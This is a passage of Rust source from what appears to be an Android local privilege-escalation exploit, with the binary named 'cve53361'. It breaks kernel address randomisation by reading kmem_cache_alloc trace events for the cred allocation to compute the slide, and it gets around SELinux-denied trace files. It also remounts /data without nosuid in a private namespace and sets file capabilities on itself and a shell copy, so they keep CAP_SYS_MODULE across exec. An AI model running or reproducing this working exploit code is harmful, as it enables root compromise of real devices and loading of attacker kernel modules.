            let _ = writeln!(f, "uid={u} setuid_rc={setuid_rc} unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok}");
            let _ = f.write_all(cap_lines.as_bytes());
            let _ = f.sync_data();
        }
        println!("[credchild-proof] uid={u} setuid_rc={setuid_rc} unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok}");
        for l in cap_lines.lines() {
            println!("[credchild-proof] {l}");
        }
        let fprobe = finit_cap_probe();
        println!("[credchild-proof] finit_cap_probe={fprobe} (ENOEXEC/-8 => CAP_SYS_MODULE effective)");
        // Capability survival without the 0x28 securebits write: the shell's
        // securebits are 0x2f and locked, so give the engine binary and a
        // /system/bin/sh copy file capabilities.  exec applies them regardless
        // of securebits, keeping CAP_SYS_MODULE for the post's loadko and the
        // rest of the post shell's environment.
        // /data is nosuid, so file capabilities on /data are ignored at
        // exec.  The proof already unshared CLONE_NEWNS; make the mount tree
        // private (so the remount cannot propagate to the system namespace)
        // and remount /data without MS_NOSUID in this namespace only.
        let c_root = std::ffi::CString::new("/").unwrap();
        let prc = unsafe {
            syscall(40 /* mount */, 0u64, c_root.as_ptr() as u64, 0u64,
                    (0x4000u64 | 0x40000u64) /* MS_REC|MS_PRIVATE */, 0u64)
        };
        println!(
            "[credchild-proof] mnt_private rc={prc} err={}",
            std::io::Error::last_os_error()
        );
        let c_data = std::ffi::CString::new("/data").unwrap();
        let rrc = unsafe {
            syscall(40 /* mount */, 0u64, c_data.as_ptr() as u64, 0u64,
                    0x20u64 /* MS_REMOUNT */, 0u64)
        };
        println!(
            "[credchild-proof] data_remount rc={rrc} err={}",
            std::io::Error::last_os_error()
        );
        let self_path = std::fs::read_link("/proc/self/exe")
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_else(|_| "/data/local/tmp/cve53361".to_string());
        let engine_cap = set_file_caps(&self_path);
        let sh_ok = stage_capped_sh();
        println!(
            "[credchild-proof] filecaps engine_path={self_path} engine_rc={engine_cap} sh={SH_CAP_PATH} sh_ok={sh_ok} remount_rc={rrc}"
        );
        // Capability survival across exec: exec the direct file path (not
        // /proc/self/exe: the magic link ignored the file caps on g142 and
        // the probe saw CapPrm/CapEff=0).  The direct exec applies the
        // security.capability we just set on self_path.
        let c_path = std::ffi::CString::new(self_path.clone()).unwrap();
        let c_arg0 = std::ffi::CString::new("cve53361").unwrap();
        let c_arg1 = std::ffi::CString::new("execprobe").unwrap();
        let c_tok = std::ffi::CString::new(token.clone()).unwrap();
        let c_post = std::ffi::CString::new(post.clone()).unwrap();
        let mut argv: Vec<*const u8> =
            vec![c_arg0.as_ptr(), c_arg1.as_ptr(), c_tok.as_ptr()];
        if !post.is_empty() {
            argv.push(c_post.as_ptr() as *const u8);
        }
        argv.push(std::ptr::null());
        let envp = [std::ptr::null::<u8>()];
        unsafe {
            syscall(221 /* execve */, c_path.as_ptr() as u64,
                    argv.as_ptr() as u64, envp.as_ptr() as u64);
        }
        println!("[credchild-proof] execve failed");
        return;
    }
    let mut waited2 = 0u64;
    while waited2 < 3_600_000 {
        if std::path::Path::new(&fin).exists() {
            break;
        }
        let ts = Timespec { sec: 0, nsec: 100_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
        waited2 += 100;
    }
    let u = unsafe { getuid() };
    let e = unsafe { syscall(175 /* geteuid */) };
    let cap = std::fs::read_to_string("/proc/self/status")
        .ok()
        .and_then(|t| {
            t.lines()
                .find(|l| l.starts_with("CapEff:"))
                .map(|l| l.trim().to_string())
        })
        .unwrap_or_default();
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(true)
        .open(&report)
    {
        let _ = writeln!(f, "uid={u} euid={e} {cap}");
        let _ = f.sync_data();
    }
    println!("[credchild] reported uid={u} euid={e} {cap}");
}

/// Tracefs call-site slide (no uhid/anchors).  Forks the engine as
/// `credchild`; the child's exec allocates its `struct cred` in
/// `prepare_creds`, whose `kmem_cache_alloc` return address is the profile's
/// `cred_alloc_link`.  The raw kmem record's `site` is that link + slide, so
/// `site - cred_alloc_link` is 2 MiB aligned only for the cred allocation.
/// Returns the single aligned slide, or None when the trace is ambiguous.
pub fn cred_site_slide() -> Option<u64> {
    let p = crate::profile::get();
    if p.cred_alloc_link == 0 {
        println!("[slide] profile has no cred_alloc_link");
        return None;
    }
    pin_cpu(0);
    // No event `id` read: the per-event id/enable files are 0640 root and
    // SELinux-denied to the shell in enforcing.  `enable_event()` goes
    // through the writable rss_stat trigger (enable_event action) instead,
    // and the raw records are parsed by the build's fixed event type.
    ensure_tracing_on();
    let tracing = tracing_on_value();
    println!(
        "[slide] tracing_on={}",
        tracing.map(|v| v.to_string()).unwrap_or_else(|| "?".to_string())
    );
    if tracing != Some(1) {
        println!("[slide] tracing_on write failed");
        return None;
    }
    if !enable_event("kmem_cache_alloc") {
        println!("[slide] enable failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let token = format!("{}", std::process::id());
    let tok = format!("{token}\0");
    let pid = unsafe { fork() };
    if pid == 0 {
        let path = b"/proc/self/exe\0";
        let a0 = b"cve53361\0";
        let a1 = b"credchild\0";
        let argv = [a0.as_ptr(), a1.as_ptr(), tok.as_ptr(), std::ptr::null()];
        unsafe {
            syscall(
                221, /* execve */
                path.as_ptr() as c_long,
                argv.as_ptr() as c_long,
                0 as c_long,
            );
            _exit(1);
        }
    }
    if pid < 0 {
        println!("[slide] fork failed");
        let _ = disable_event("kmem_cache_alloc");
        return None;
    }
    println!("[slide] exec child pid={pid}");
    let mut seen: Vec<u64> = Vec::new();
    let mut grace = 0u32;
    for _ in 0..600 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            if !seen.is_empty() {
                grace += 1;
                if grace >= 6 {
                    break;
                }
            }
            let ts = Timespec { sec: 0, nsec: 2_000_000 };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse_any(&buf, 0, &mut evs);
        for x in evs.iter().filter(|x| {
            x.pid == pid
                && x.ev == EV_KMEM_CACHE_ALLOC
                && (x.req == p.cred_req || x.req2 == p.cred_req)
        }) {
            let cand = x.site.wrapping_sub(p.cred_alloc_link);
            println!(
                "[slide] cand site=0x{:x} alloc={} slide=0x{:x}",
                x.site, x.alloc, cand
            );
            if cand != 0 && (cand & 0x1f_ffff) == 0 && !seen.contains(&cand) {
                seen.push(cand);
            }
        }
        if !seen.is_empty() {
            grace += 1;
            if grace >= 6 {
                break;
            }
        }
    }
    // The child waits for the chain's go marker; this command never writes it.
    let _ = unsafe { syscall(129 /* kill */, pid as c_long, 9 as c_long) };
    let _ = disable_event("kmem_cache_alloc");
    if seen.len() == 1 {
        println!("[slide] slide=0x{:x}", seen[0]);
        Some(seen[0])
    } else {
        println!("[slide] candidates={seen:?} (not a single aligned slide)");
        None
    }
}
